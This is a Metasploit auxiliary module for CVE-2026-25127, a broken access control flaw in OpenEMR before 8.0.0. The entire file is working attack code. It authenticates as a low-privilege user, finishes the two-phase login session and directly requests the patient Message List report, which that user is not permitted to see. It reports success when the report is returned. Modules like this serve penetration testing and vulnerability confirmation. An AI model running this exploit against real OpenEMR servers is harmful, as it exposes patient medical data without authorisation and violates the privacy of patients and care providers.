##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message List Report Broken Access Control',
        'Description' => %q{
          interface/reports/message_list.php in OpenEMR prior to 8.0.0 lacked a
          server-side ACL check, so a low-privilege user without the patients/med
          ACL could view the patient Message List report by direct request. Patch
          ad902d6 (8.0.0) adds AclMain::aclCheckCore('patients','med').

          This is a confirm-only module: it authenticates as a low-privilege Front
          Office user and issues a direct GET to the Message List report. If the
          report is returned instead of an authorization denial, the target is
          vulnerable (missing patients/med ACL, CWE-284).
        },
        'Author' => [
          'Rezwanul Haque', # original research / PoC
          'AMENDER'         # module synthesis
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25127']
        ],
        'DisclosureDate' => '2026-02-20',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Low-privilege OpenEMR username', 'lowpriv']),
        OptString.new('PASSWORD', [true, 'Password for the low-privilege user', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default'])
      ]
    )
  end

  # Best-effort GET of the login screen to seed a PHP session and capture any
  # cookies. The session cookie is also (re)issued on the login POST itself, so
  # a missing cookie here is NOT fatal -- mirror the working PoC which simply
  # relies on the requests.Session jar populated by the first response.
  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    return '' unless res

    cookies = res.get_cookies
    cookies.to_s
  end

  # POST the login, then finalize the two-phase (token_main) session.
  # Returns the finalized cookie jar on success, nil on failure.
  def authenticate(cookies)
    opts = {
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    }
    opts['cookie'] = cookies unless cookies.nil? || cookies.empty?

    res = send_request_cgi(opts)

    unless res
      print_error('No response to the login request')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    # Transport-OK is 200/301/302/303; only treat explicit failure signals as a failure.
    unless [200, 301, 302, 303].include?(res.code)
      print_error("Login returned unexpected HTTP #{res.code}")
      return nil
    end

    if location.include?('login_screen.php') || location.include?('error=1') ||
       body.include?('login_screen.php') || body.include?('error=1')
      print_error('Authentication failed (bad credentials or site)')
      return nil
    end

    # Session id rotates on successful login -- refresh the jar.
    fresh = res.get_cookies
    cookies = fresh unless fresh.nil? || fresh.empty?

    # Two-phase login (7.0.3+): the session is not authenticated until the
    # main.php?token_main=... redirect target is fetched.
    unless location.include?('token_main')
      print_error('Login did not return a token_main redirect; cannot finalize session')
      return nil
    end

    final = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, location.sub(%r{^.*?/interface/}, 'interface/')),
      'cookie' => cookies
    )

    # Fall back to a direct fetch of the absolute/relative Location if the rewrite missed.
    final ||= send_request_cgi('method' => 'GET', 'uri' => location, 'cookie' => cookies)

    unless final
      print_error('No response finalizing the token_main session')
      return nil
    end

    fresh = final.get_cookies
    cookies = fresh unless fresh.nil? || fresh.empty?

    cookies
  end

  def run
    cookies = seed_session

    cookies = authenticate(cookies)
    return if cookies.nil?

    print_status("Authenticated as low-privilege user '#{datastore['USERNAME']}'")

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      'cookie' => cookies,
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless res
      print_error('No response to the Message List report request')
      return
    end

    body = res.body.to_s

    # Any of these indicate the request was rejected / not actually authenticated.
    fail_markers = [
      'Not authorized',
      'Access denied',
      'login_screen.php',
      'unauthorized',
      'Site ID is missing',
      'session timeout',
      'Session Timeout'
    ]

    hit = fail_markers.find { |m| body.downcase.include?(m.downcase) }
    if hit
      print_error("Access was denied or session invalid (marker: '#{hit}') -- target not vulnerable")
      return
    end

    # Confirm strictly on the report marker in the body, never on status alone.
    unless body.downcase.include?('message list')
      print_error("Response did not contain the expected 'Message List' report marker -- not vulnerable")
      return
    end

    print_good("VULNERABLE: low-privilege user retrieved the 'Message List' report without the patients/med ACL (HTTP #{res.code})")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: name,
      refs: references,
      info: "Low-privilege user '#{datastore['USERNAME']}' accessed interface/reports/message_list.php (CVE-2026-25127)"
    )
  end
end
